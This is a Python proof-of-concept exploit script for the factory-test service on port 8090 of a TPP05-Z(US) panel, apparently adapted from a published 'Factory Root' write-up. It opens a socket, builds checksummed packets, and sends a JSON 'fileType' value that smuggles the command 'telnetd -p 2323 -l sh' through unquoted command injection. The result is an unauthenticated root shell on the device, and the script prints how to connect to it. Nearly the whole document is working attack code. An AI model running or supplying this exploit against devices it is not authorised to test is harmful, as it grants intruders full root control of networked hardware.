#!/usr/bin/env python3
"""TPP05-Z(US) 8090 factory-test PoC (from robolegion.com 'Factory Root').
Must be the FIRST connection to 8090 after a panel reboot.
Starts a temporary (until reboot) root telnetd on 2323 via unquoted fileType injection."""
import json
import socket
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "192.168.5.140"
TELNET_PORT = 2323


def recv_exact(sock, size):
    data = bytearray()
    while len(data) < size:
        chunk = sock.recv(size - len(data))
        if not chunk:
            raise RuntimeError("connection closed")
        data.extend(chunk)
    return bytes(data)


def call(sock, command, payload=b"", timeout=8):
    sock.settimeout(timeout)
    packet = (b"\x55\xaa\x00" + bytes([command])
              + len(payload).to_bytes(2, "big") + payload)
    sock.sendall(packet + bytes([sum(packet) & 0xFF]))
    header = recv_exact(sock, 6)
    if header[:2] != b"\x55\xaa":
        raise RuntimeError(f"invalid response header: {header!r}")
    size = int.from_bytes(header[4:6], "big")
    response = recv_exact(sock, size + 1)
    return response[:-1].decode("utf-8", errors="replace")


payload = json.dumps({
    "fileType": f"x;telnetd -p {TELNET_PORT} -l sh;",
    "size": 1,
    "md5": "0" * 32,
}, separators=(",", ":")).encode()

with socket.create_connection((HOST, 8090), timeout=8) as sock:
    print("enter_prod:", call(sock, 0x00))
    print("gdl_start:", call(sock, 0x40, payload))
    print("gdl_doing:", call(sock, 0x41, b"X"))
    print("gdl_finish:", call(sock, 0x42))

print(f"Temporary root shell: telnet {HOST} {TELNET_PORT}")
